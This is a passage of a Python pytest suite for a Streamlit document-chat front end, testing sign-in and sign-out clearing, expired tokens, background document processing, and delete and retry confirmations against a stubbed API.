    assert "Error: The email or the password is not right." in texts(app)
    assert "token" not in app.session_state and not app.chat_input
    app = fill_in(app, "ann@example.com", "correct horse battery", "sign-in-button")
    assert app.session_state["token"] == "token:ann@example.com" and app.chat_input


def test_the_password_is_not_kept_or_shown_after_signing_in(api: StubApi):
    app = fill_in(
        open_screen(None), "ann@example.com", "correct horse battery", "create-account-button"
    )
    kept = repr([app.session_state[k] for k in kept_state(app)]) + "".join(
        texts(app) + markdown_texts(app)
    )
    assert "correct horse battery" not in kept


def test_signing_out_clears_everything_the_person_had_on_screen(api: StubApi):
    api.documents_of["ann@example.com"] = [DOCUMENT]
    app = ask(open_screen("ann@example.com"), "What dropout rate was used?")
    assert "The dropout rate was 0.1 [1]." in markdown_texts(app)
    # The session has the ID of the chat, and what was said is with the API.
    assert "chat_id" in app.session_state
    assert "dropout" not in repr([app.session_state[key] for key in kept_state(app)])
    app.button(key="sign-out-button").click().run()
    assert [b.label for b in app.button] == ["Sign in", "Create account"]
    shown = "\n".join(texts(app) + markdown_texts(app))
    assert "paper.pdf" not in shown and "dropout" not in shown and "ann@example.com" not in shown
    assert not app.chat_message and not app.expander
    assert kept_state(app) == []


def test_the_next_person_to_sign_in_sees_nothing_of_the_one_before(api: StubApi):
    api.documents_of["ann@example.com"] = [DOCUMENT]
    api.documents_of["ben@example.com"] = []
    api.accounts["ben@example.com"] = "another long password"
    app = ask(open_screen("ann@example.com"), "What dropout rate was used?")
    app.button(key="sign-out-button").click().run()
    app = fill_in(app, "ben@example.com", "another long password", "sign-in-button")
    shown = "\n".join(texts(app) + markdown_texts(app))
    assert "Signed in as ben@example.com" in shown and "No documents yet." in shown
    assert "paper.pdf" not in shown and "dropout" not in shown and "ann@example.com" not in shown
    assert not app.chat_message
    assert "chat_id" not in app.session_state


def test_signing_in_as_someone_else_without_signing_out_first_also_clears_the_screen(api: StubApi):
    """A screen left open on the form (a second tab, say) still starts from nothing."""
    app = open_screen(None)
    api.chats["anns"] = [api.message("user", "done", "Ann's private question")]
    app.session_state["chat_id"] = "anns"
    api.accounts["ben@example.com"] = "another long password"
    app = fill_in(app, "ben@example.com", "another long password", "sign-in-button")
    assert "Ann's private question" not in "\n".join(texts(app))
    assert "chat_id" not in app.session_state


@pytest.mark.parametrize("what", ["list", "question"])
def test_a_401_while_using_the_screen_returns_to_the_form_with_a_plain_message(
    api: StubApi, what: str
):
    api.documents.append(DOCUMENT)
    app = open_screen("ann@example.com")
    assert "paper.pdf\n2 pages, ready" in texts(app)
    api.signed_out = True  # the token ran out, or the API was restarted
    if what == "list":
        app.run()
    else:
        ask(app, "A question?")
    assert [b.label for b in app.button] == ["Sign in", "Create account"]
    assert texts(app) == ["Your sign-in has ended. Sign in again."]
    assert kept_state(app) == []
    assert not app.exception


def test_the_sign_in_form_has_a_fixed_place_that_the_signed_in_screen_empties(api: StubApi):
    """Streamlit keeps what the last run showed until the new run writes at the same place.
    So the form must be at a place that the signed-in screen also makes, and leaves empty."""
    api.documents.append(DOCUMENT)  # so the hint above the chat stays empty
    signed_out = layout(open_screen(None).main)
    signed_in = layout(open_screen("ann@example.com").main)
    assert signed_out[:3] == signed_in[:3] == ["title", "caption", "empty"]
    assert signed_out[3] == "flex_container"  # the form, in the place that ...
    assert signed_in[3] == "empty"  # ... the signed-in screen makes and leaves empty


# ---- documents that are processed in the background -------------------------------------------


def test_a_document_that_is_waiting_or_being_processed_says_so(api: StubApi):
    api.documents += [
        {**DOCUMENT, "id": "1", "filename": "new.pdf", "status": "queued", "progress": 0},
        {**DOCUMENT, "id": "2", "filename": "busy.pdf", "status": "processing", "progress": 40},
    ]
    shown = texts(open_screen())
    assert "new.pdf\nWaiting to be processed" in shown
    assert "busy.pdf\nProcessing: 40%" in shown


def test_the_list_refreshes_by_itself_only_while_a_document_is_not_finished(
    api: StubApi, monkeypatch: pytest.MonkeyPatch
):
    every: list[Any] = []
    real = st.fragment

    def spy(*args: Any, **kwargs: Any) -> Any:
        every.append(kwargs.get("run_every"))
        return real(*args, **kwargs)

    monkeypatch.setattr(st, "fragment", spy)
    api.documents.append({**DOCUMENT, "status": "processing", "progress": 10})
    open_screen()
    api.documents[:] = [DOCUMENT]
    open_screen()
    assert every == [2, None]  # a timer while it waits; none once everything is finished


def test_a_failed_document_has_a_try_again_button_that_queues_it_again(api: StubApi):
    api.documents.append({**DOCUMENT, "status": "failed", "error": "Something went wrong."})
    app = open_screen()
    assert "paper.pdf\nfailed: Something went wrong." in texts(app)
    app.button(key="retry-1").click().run()
    assert [r.path for r in api.requests if r.method == "POST"] == ["/documents/1/retry"]
    assert "paper.pdf\nWaiting to be processed" in texts(app)
    assert not [b for b in app.sidebar.button if b.key == "retry-1"]


def test_deleting_asks_first_and_names_the_file(api: StubApi):
    api.documents.append({**DOCUMENT, "filename": "my *paper*.pdf"})
    app = open_screen()
    app.button(key="delete-1").click().run()
    assert "Delete my *paper*.pdf? This cannot be undone." in texts(app)
    assert [r for r in api.requests if r.method == "DELETE"] == []  # nothing is deleted yet
    app.button(key="cancel-1").click().run()
    assert [r for r in api.requests if r.method == "DELETE"] == []
    assert not [b for b in app.sidebar.button if b.key == "confirm-1"]
    app.button(key="delete-1").click().run()
    app.button(key="confirm-1").click().run()
    assert [r.path for r in api.requests if r.method == "DELETE"] == ["/documents/1"]
    assert "No documents yet." in texts(app) and "Deleting my *paper*.pdf." in texts(app)


def test_a_document_that_cannot_be_deleted_shows_why_at_its_own_place(api: StubApi):
    api.documents.append(DOCUMENT)
    api.route("DELETE", r"/documents/[^/]+", lambda r: json_reply(500, {"message": "Not *now*."}))
    app = open_screen()
    app.button(key="delete-1").click().run()
    app.button(key="confirm-1").click().run()
    assert "Error: Not *now*." in texts(app) and "paper.pdf\n2 pages, ready" in texts(app)


# ---- the list and a running question ----------------------------------------------------------


def test_a_question_is_not_dropped_when_the_last_document_finishes_during_the_run(api: StubApi):
    """A whole run used to read the list twice (the sidebar, then the list itself). When the
    last document finished between the two reads, a rerun came before the question was asked."""
    reads = {"processing_left": 99}

    def documents(request: Any) -> Any:
        state = "processing" if reads["processing_left"] > 0 else "ready"
        reads["processing_left"] -= 1
        return json_reply(200, [{**DOCUMENT, "status": state, "progress": 50}])

    api.route("GET", "/documents", documents)
    app = open_screen()  # something is still being processed

    def list_reads() -> int:
        return len([r for r in api.requests if r.method == "GET" and r.path == "/documents"])

    reads["processing_left"] = 1  # the first read of the next run says so, the second would not
    before = list_reads()
    ask(app, "What was the dropout rate?")
    asked = [r.path for r in api.requests if r.method == "POST" and "/messages" in r.path]
    assert len(asked) == 1  # the question was sent, not dropped by a rerun
    assert list_reads() - before == 1  # and a whole run reads the list once
    assert [m.name for m in app.chat_message] == ["user", "assistant"]


def test_buttons_of_the_list_never_ask_for_a_rerun_of_the_fragment(
    api: StubApi, monkeypatch: pytest.MonkeyPatch
):
    """``st.rerun(scope="fragment")`` raises in a whole run, and Streamlit merges a click in the
    list with a whole run that is already waiting. The state is changed in callbacks instead."""
    scopes: list[str] = []
    real = st.rerun

    def spy(*args: Any, **kwargs: Any) -> Any:
        scopes.append(kwargs.get("scope", "app"))
        return real(*args, **kwargs)

    monkeypatch.setattr(st, "rerun", spy)
    api.documents.append(DOCUMENT)
    app = open_screen()
    app.button(key="delete-1").click().run()
    assert app.session_state["confirm_delete"] == "1"
    app.button(key="cancel-1").click().run()
    assert "confirm_delete" not in app.session_state
    app.button(key="delete-1").click().run()
    app.button(key="confirm-1").click().run()
    assert "confirm_delete" not in app.session_state
    assert "fragment" not in scopes


def test_a_message_about_one_document_stays_until_the_next_action_on_it(api: StubApi):
    api.documents += [
        DOCUMENT,
        {**DOCUMENT, "id": "2", "filename": "other.pdf"},
    ]
    api.route("DELETE", r"/documents/[^/]+", lambda r: json_reply(500, {"message": "Not now."}))
    app = open_screen()
    app.button(key="delete-1").click().run()
    app.button(key="confirm-1").click().run()
    assert texts(app).count("Error: Not now.") == 1
    app.run()  # the list is drawn again (it is every 2 s while another document is unfinished)
    assert texts(app).count("Error: Not now.") == 1  # the message is still there
    app.button(key="delete-2").click().run()  # an action on another document does not clear it
    assert texts(app).count("Error: Not now.") == 1
    app.button(key="delete-1").click().run()  # the next action on this one does
    assert "Error: Not now." not in texts(app)
    assert "Delete paper.pdf? This cannot be undone." in texts(app)


def test_a_citation_without_a_passage_has_no_empty_expander(api: StubApi):
    api.documents.append(DOCUMENT)
    api.passage = None
    app = ask(open_screen(), "What?")
    assert "[1] paper.pdf, pages 1-2" in texts(app) or any("[1] paper.pdf" in t for t in texts(app))
    assert not app.expander


# ---- a click in the list that Streamlit merges with a question --------------------------------


def questions_asked(api: StubApi) -> list[str]:
    return [r.path for r in api.requests if r.method == "POST" and "/messages" in r.path]


def methods(api: StubApi, method: str) -> list[str]:
    return [r.path for r in api.requests if r.method == method and "/messages" not in r.path]


@pytest.mark.parametrize("what", ["retry", "confirm"])
def test_a_click_that_streamlit_merges_with_a_question_does_not_drop_the_question(
    api: StubApi, what: str
):
    """A click comes while a question is being answered; Streamlit runs it together with the
    next whole run. Staged: click without running, set the question, then one run."""
    api.documents.append({**DOCUMENT, "status": "failed", "error": "No."})
    app = open_screen()
    if what == "confirm":
        app.button(key="delete-1").click().run()
    app.button(key=f"{what}-1").click()
    app.chat_input[0].set_value("What was the dropout rate?")
    app.run()
    assert not app.exception
    assert len(questions_asked(api)) == 1  # the question was sent
    assert [m.name for m in app.chat_message] == ["user", "assistant"]  # and is on the screen
    sent = methods(api, "POST" if what == "retry" else "DELETE")
    assert [p for p in sent if p != "/chats"] == [
        "/documents/1/retry" if what == "retry" else "/documents/1"
    ]  # and the action happened once


def test_a_confirmed_deletion_never_runs_again_on_a_later_action(api: StubApi):
    api.documents.append(DOCUMENT)
    app = open_screen()
    app.button(key="delete-1").click().run()
    api.route("GET", "/documents", lambda r: json_reply(500, {"message": "List is away."}))
    app.button(key="confirm-1").click().run()  # the deletion is sent; reading the list fails
    assert "Error: List is away." in texts(app)
    assert methods(api, "DELETE") == ["/documents/1"]
    api.route("GET", "/documents", lambda r: json_reply(200, [DOCUMENT]))
    ask(app, "What was the dropout rate?")  # an unrelated action
    assert methods(api, "DELETE") == ["/documents/1"]  # no second deletion
    assert len(questions_asked(api)) == 1


@pytest.mark.parametrize("what", ["retry", "confirm"])
def test_an_ended_sign_in_in_a_click_leads_to_the_sign_in_form(api: StubApi, what: str):
    api.documents.append({**DOCUMENT, "status": "failed", "error": "No."})
    api.route("POST", r"/documents/[^/]+/retry", lambda r: api.ended())
    api.route("DELETE", r"/documents/[^/]+", lambda r: api.ended())
    app = open_screen()
    if what == "confirm":
        app.button(key="delete-1").click().run()
    app.button(key=f"{what}-1").click().run()
    assert [b.label for b in app.button] == ["Sign in", "Create account"]
    assert texts(app) == ["Your sign-in has ended. Sign in again."]
